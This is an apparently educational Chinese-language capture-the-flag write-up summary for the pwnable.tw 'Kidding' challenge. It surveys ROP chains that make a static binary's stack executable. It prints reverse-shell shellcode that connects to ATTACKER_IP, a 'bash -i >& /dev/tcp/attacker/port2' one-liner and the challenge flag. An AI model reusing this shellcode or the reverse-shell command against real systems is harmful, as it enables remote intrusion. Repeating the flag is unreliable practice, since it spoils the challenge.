---
tags:
  - stack-buffer-overflow
  - rop
  - seccomp-bypass
  - reverse-shell
platform: pwnable.tw
points: 300
arch: i386
libc: static
relro: partial
canary: no
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "在标准流已关闭的静态二进制中，利用栈缓冲区溢出构造 ROP 链以建立反向 socket 连接。"
proof-of-concept: no
---

# Kidding — pwnable.tw (300 分)

[← 返回 pwnable.tw 题目索引](README.md)

> `nc chall.pwnable.tw 10303`
>
> Flag: `FLAG{Ar3_y0u_k1dd1ng_m3}`

## 题目概览

一个静态链接的 i386 二进制，存在一个简单的栈缓冲区溢出 —— 但有一个残酷的转折：`main()` 在**返回之前**调用 `close(0); close(1); close(2)`，销毁了所有标准 I/O 文件描述符。劫持返回地址后，既没有 stdin/stdout/stderr，也没有第二次读取 —— 一切都必须塞进最初那次 `read(0, buf, 0x64)` 的 100 字节中。

flag 不能直接 `cat`：`/home/flag/I_am_fl4g` 属于用户 `flag`，必须交互式地调用 setuid 助手 `/home/flag/get_flag`（`echo ./I_am_fl4g | ./get_flag`）。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO
  Stack:    No canary found
  NX:       NX enabled
  PIE:      No PIE (0x8048000)
  Type:     Statically linked
```

## 漏洞

### V1 — 栈缓冲区溢出（到保存的 EIP 有 12 字节溢出）

**根因：** `main()` 最多把 `0x64`（100）字节读入位于 `ebp-8` 的 8 字节栈缓冲区，到保存的返回地址距离为 12 字节，其后还有约 88 字节的 ROP/shellcode 空间。

```asm
; main (simplified)
sub    esp, 0x10           ; allocate 16 bytes (buf at ebp-8)
push   0x64                ; count = 100
lea    eax, [ebp-0x8]      ; buf
push   eax
push   0x0                 ; fd = stdin
call   read                ; read(0, ebp-8, 0x64)

; ... close(0); close(1); close(2); ...
leave
ret                        ; hijacked return address
```

**布局：**

```text
[ebp-8]  buf (8 bytes)
[ebp]    saved EBP (4 bytes)  ← 12 bytes padding total
[ebp+4]  saved EIP            ← overflow target
[ebp+8]  ... ~88 bytes of ROP + shellcode space
```

**约束：** `main` 关闭全部三个文件描述符后，程序**没有任何 I/O**。exploit 必须完全依靠这一个 100 字节的 payload 建立新的通信通道（反向 TCP shell）。

## 关键符号（No PIE，静态链接）

| 符号 | 地址 | 用途 |
|--------|---------|---------|
| `__stack_prot` | `0x080e9fec` | 运行时栈保护标志（设为 7 = RWX） |
| `__libc_stack_end` | `0x080e9fc8` | 指向栈末端的指针（传给 `_dl_make_stack_executable`） |
| `_dl_make_stack_executable` | `0x0809a080` | 调用 `mprotect` 使栈可执行 |
| `_dl_make_stack_executable_hook` | `0x080ea9f4` | 函数指针，可递增以调用上面的函数 |
| `mprotect` | `0x0806dd40` | 直接的 `mprotect` 系统调用封装 |
| `jmp esp` | `0x080bd13b` | 跳到位于 ROP 链之后的 shellcode 的 gadget |
| `push esp; ret` | `0x080b8546` | `jmp esp` 的替代方案 |

## 利用路径

所有解法都采用相同的总体结构：**使栈可执行 → `jmp esp` → 反向 shell shellcode**。它们的差异在于如何使栈可执行，以及如何处理 fd 已关闭的 I/O 问题。

---

### 路径 A — `_dl_make_stack_executable` + `jmp esp` + 反向 Shell（最常见）

**使用者：** 约 80% 的解法（8、59、81、186、278、370、550、821、1074、1351、1986、3498、6247、7905、10128、21778、29544、35463、exp.py）

**ROP 链（36 字节）：**

```python
# Set __stack_prot = 7 (PROT_READ | PROT_WRITE | PROT_EXEC)
rop  = p32(POP_EDX) + p32(__stack_prot)
rop += p32(POP_EAX) + p32(7)
rop += p32(MOV_PTR_EDX_EAX)          # [__stack_prot] = 7
# Call _dl_make_stack_executable(&__libc_stack_end)
rop += p32(POP_EAX) + p32(__libc_stack_end)
rop += p32(_dl_make_stack_executable)
rop += p32(JMP_ESP)                   # jump into shellcode below
```

**Stage-1 Shellcode（约 52 字节，位于现在可执行的栈上）：**

由于 fd 0/1/2 已关闭，`socket()` 会返回 fd 0（最小的可用描述符）。shellcode 会：
1. `socket(AF_INET, SOCK_STREAM, 0)` → 返回 fd 0
2. `connect(0, {attacker_ip, attacker_port}, 16)` → 建立反向 TCP 连接
3. 然后二选一：
   - `read(0, esp, large_size)` → 从 socket 读取 stage-2 shellcode，然后 `jmp esp` / `call ecx` 跳进去执行
   - 直接 `execve("/bin/sh", NULL, NULL)`（shell 从 fd 0 的 socket 获得 stdin，但没有 stdout）

```asm
; Typical stage-1: socket + connect + read stage-2
push 0x66          ; sys_socketcall
pop  eax
push 0x1           ; SYS_SOCKET
pop  ebx
xor  edx, edx
push edx           ; protocol = 0
push ebx           ; SOCK_STREAM = 1
push 0x2           ; AF_INET = 2
mov  ecx, esp
int  0x80          ; socket() → fd 0

mov  al, 0x66      ; sys_socketcall
push ATTACKER_IP   ; sin_addr (network order)
push PORT_AND_AF   ; sin_port (BE) + AF_INET
mov  ecx, esp
push 0x10          ; addrlen = 16
push ecx           ; sockaddr *
push edx           ; sockfd = 0
mov  ecx, esp
inc  ebx           ; ebx = 3 = SYS_CONNECT
int  0x80          ; connect()

mov  al, 0x3       ; sys_read
xor  ebx, ebx      ; fd = 0
mov  ecx, esp       ; buf = stack
mov  dl, 0x40       ; count
int  0x80           ; read stage-2
jmp  ecx            ; execute stage-2
```

**Stage-2 Shellcode（通过 socket 发送）：**

```asm
; dup2(0, 1); dup2(0, 2); execve("/bin/sh", NULL, NULL)
push 0x3f; pop eax; xor ebx, ebx; push 1; pop ecx; int 0x80  ; dup2(0, 1)
push 0x3f; pop eax; xor ebx, ebx; push 2; pop ecx; int 0x80  ; dup2(0, 2)
xor eax, eax; push eax
push 0x68732f2f; push 0x6e69622f  ; "//sh", "/bin"
mov ebx, esp; xor ecx, ecx; cdq
mov al, 0xb; int 0x80              ; execve("/bin/sh")
```

**路径 A 内的变体：**

- **单阶段 execve（无 dup2）：** 一些解法跳过 stage-2 读取并调用 `execve("/bin/sh")`，直接放在 `connect` 之后。该 shell 从 socket（fd 0）获得 stdin，但没有 stdout。随后它们从第一个 shell 内部使用 `bash -c "bash -i >& /dev/tcp/attacker/port2 0>&1"` 启动一个拥有完整 I/O 的第二个反向 shell。
- **两个独立的监听器：** 一个端口用于初始回连，另一个端口用于从第一个 shell 内部启动的 `bash` 反向 shell。
- **用 `push ebp` 构造 "/bin"：** 一些解法在溢出时把 `/bin` 存入 `ebp`（覆盖保存的 EBP），并在 shellcode 中使用 `push ebp` 来构造 `/bin/sh` 字符串，从而节省字节。
- **Bore/ngrok 隧道：** 对于位于 NAT 后的攻击者，一些人使用 `bore.pub` 或 `ngrok` 把本地端口暴露到公网。

---

### 路径 B — 直接调用 `mprotect` + 反向 Shell

**使用者：** 解法 14、81、363、664、1074（变体）

这些解法不调用 `_dl_make_stack_executable`，而是直接对 BSS 或栈页调用 `mprotect`。这会占用更多 ROP 字节，但省去了 `__stack_prot` / `__libc_stack_end` 的设置。

```python
# mprotect(addr, 0x1000, 7)
rop  = p32(mprotect_addr)
rop += p32(POP3_RET)         # pop ebx; pop esi; pop edi; ret
rop += p32(page_addr)        # addr (BSS or stack page)
rop += p32(0x1000)           # len
rop += p32(7)                # prot = RWX
# ... pivot or jmp to shellcode
```

一些解法对 BSS 页执行 `mprotect`，通过 `strcpy`/`memcpy`/`rep movsd` 把 shellcode 复制过去，然后跳转到那里执行。这样无需知道精确的栈地址，但需要更多 ROP gadget，使得 payload 更加紧凑。

---

### 路径 C — 纯 ROP（无 Shellcode）

**使用者：** 解法 14（stage-2）、1074（服务端）

这些解法不把栈设为可执行，而是仅靠 ROP gadget 完成整个 `socket → connect → read` 序列（stage-1 不需要执行 shellcode）。随后通过 socket 发送的 stage-2 payload 使用 ROP 链调用 `dup2` 和 `execve`。

在 100 字节的预算内，这种做法受限得多 —— 解法 14 使用了极度压缩的 ROP，通过计算寄存器值以及 `stosd` gadget 在运行时构造 sockaddr 结构体。

---

### 路径 D — 递增 `_dl_make_stack_executable_hook`

**使用者：** 解法 13204、21778

这些解法不向 `__stack_prot` 写入 7 并直接调用 `_dl_make_stack_executable`，而是：
1. 把 `ebp` 设为 `__libc_stack_end - 0x18`（以便 `_dl_make_stack_executable` 读取正确的值）
2. 递增 `_dl_make_stack_executable_hook`，使其指向真正的函数
3. 通过该 hook 调用

这样用 `inc dword ptr [ecx]; ret` 取代 `pop edx; pop eax; mov [edx], eax; ret` 序列，可以节省几个字节。

```python
rop += p32(POP_ECX) + p32(_dl_make_stack_executable_hook)
rop += p32(INC_DWORD_ECX)     # increment the hook pointer
rop += p32(0x080937f0)        # call through the hook
rop += p32(JMP_ESP)
```

---

### 路径 E — `sys_socket`/`sys_connect`：在 ROP 中直接使用 `int 0x80` 系统调用

**使用者：** 解法 35463

使用较新的 Linux 系统调用号（`sys_socket` = 0x167，`sys_connect` = 0x16a），而不是复用的 `sys_socketcall`（0x66）。这避免了 `socketcall` 所需的嵌套参数指针设置，并且可以稍加紧凑。

## 利用原语汇总

| 原语 | 技术 | 字节数 |
|-----------|-----------|-------|
| 栈可执行 | `_dl_make_stack_executable` | 约 36 字节 ROP |
| 栈可执行 | 直接调用 `mprotect` | 约 24-32 字节 ROP |
| 栈可执行 | Hook 递增技巧 | 约 28 字节 ROP |
| 反向 TCP（stage-1） | `socketcall(socket)` + `socketcall(connect)` + `read` | 约 48-52 字节 shellcode |
| 反向 TCP（stage-1） | `sys_socket` + `sys_connect` + `read`（直接系统调用） | 约 40-48 字节 shellcode |
| 完整 shell（stage-2） | `dup2(0,1)` + `dup2(0,2)` + `execve("/bin/sh")` | 约 30-40 字节 shellcode |
| 完整 shell（无 stage-2） | `execve("/bin/sh")` + 从内部启动 bash 反向 shell | 单阶段，但需要 2 个监听器 |

## 偏移（静态二进制，No PIE）

```python
# ROP gadgets
POP_EAX        = 0x080b8536   # pop eax; ret
POP_EDX        = 0x0806ec8b   # pop edx; ret
POP_ECX        = 0x080583c9   # pop ecx; ret
MOV_PTR_EDX    = 0x0805462b   # mov dword ptr [edx], eax; ret
JMP_ESP        = 0x080bd13b   # jmp esp
PUSH_ESP_RET   = 0x080b8546   # push esp; ret

# Key symbols
__stack_prot                 = 0x080e9fec
__libc_stack_end             = 0x080e9fc8
_dl_make_stack_executable    = 0x0809a080
_dl_make_stack_executable_hook = 0x080ea9f4
mprotect                     = 0x0806dd40

# Syscall
INT_0x80       = 0x0806c825   # int 0x80
SYSCALL        = 0x0806f290   # int 0x80; ret (alternative)
```

## 获取 Flag

flag 文件 `/home/flag/I_am_fl4g` 不是全局可读的。setuid 助手 `/home/flag/get_flag` 从 stdin 读取一个路径，将其与 `"./I_am_fl4g"` 比较，然后打印 flag：

```bash
cd /home/flag && echo ./I_am_fl4g | ./get_flag
# → "Here is your flag: FLAG{Ar3_y0u_k1dd1ng_m3}"
```

## 解法 write-up

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `8.md` | A | `_dl_make_stack_executable` + 两阶段反向 shell | 干净的双脚本方案 |
| `14.md` | C | 纯 ROP socket+connect+read；stage-2 是 ROP `execve` | stage-1 无 shellcode |
| `59.md` | A | `_dl_make_stack_executable` + 反向 shell + bash 第二 shell | 使用 `ebp` = `/bin` 技巧 |
| `81.md` | A | `_dl_make_stack_executable` + stage-1+2 | 标准的双监听器设置 |
| `186.md` | A | `_dl_make_stack_executable` + 单阶段 `execve` | 只有 stdin 的反向 shell + 用 bash 获取 stdout |
| `278.md` | A（Ruby） | `or [eax-7], ebp` gadget 设置 `__stack_prot` | 不寻常的 gadget 选择；`exec >&0` 获取 stdout |
| `363.md` | B | 对 BSS 执行 `mprotect` + `rep movsd` 复制 + 反向 shell | 把 shellcode 复制到 BSS 页 |
| `370.md` | A | `_dl_make_stack_executable` + 回连 + 返回 main | 两阶段：stage-1 返回 main 进行第二次 payload |
| `550.md` | A | `_dl_make_stack_executable` + `dup2` + `connect` + `execve` | 全部在一个阶段内，端口 512 技巧 |
| `664.md` | B | 对栈执行 `mprotect` + 通过 `stosd` gadget 的 socketcall | 运行时通过 `stosd` 存储 sockaddr |
| `821.md` | A | `_dl_make_stack_executable` + 回连 + 通过 syscall 0x167/0x16a 的 `dup2(0,1)` | 使用直接 socket 系统调用 |
| `1074.md` | C + A | Stage-1：ROP `socket+connect+read`；stage-2：含 `dup2+execve` 的 ROP 链 | 两阶段均为纯 ROP |
| `1351.md` | A | 标准的 `_dl_make_stack_executable` | 干净精简的脚本 |
| `1986.md` | A | `_dl_make_stack_executable` + `read(esp)` + stage-2 | 两阶段，第二次通过 socket 读取 |
| `3498.md` | A | `_dl_make_stack_executable` + `pop dword [ecx]` gadget | 用 `pop dword [ecx]; ret` 写入 `__stack_prot` |
| `6247.md` | B | `mprotect` BSS + `strcpy` + `add esi, ecx; jmp ebx` 迁移 | 通过 strcpy 链把 shellcode 复制到 BSS |
| `7905.md` | A | 标准做法 + `push esp; ret` 变体 | 干净的双文件 exploit |
| `10128.md` | A | `mov eax, 7` gadget + `push esp; ret` | 省字节的 `mov eax, 7` 立即数 |
| `13204.md` | D | `_dl_make_stack_executable_hook` 递增 | 通过 hook 间接调用节省 ROP 字节 |
| `21778.md` | D | Hook 递增 + stage-1 中的 `dup2` | 同样的 hook 技巧，shellcode 略有不同 |
| `29544.md` | A | 标准做法 + 直接 `sys_socket`/`sys_connect` 系统调用 | 使用较新的系统调用号 |
| `35463.md` | E | `mprotect` + `sys_socket`/`sys_connect` 直接系统调用 | 对隧道主机名做 DNS 解析 |

## 文件

| 文件 | 说明 |
|------|-------------|
| `exp.py` | 可用的 exploit 脚本（标准库 socket，bore 隧道） |
| `desc.txt` | 题目描述 |
| `artifacts/` | 原始题目二进制 |
| `tools/` | Bore 隧道客户端二进制 |
| `solution/*.md` | 社区 write-up（67 篇解法） |
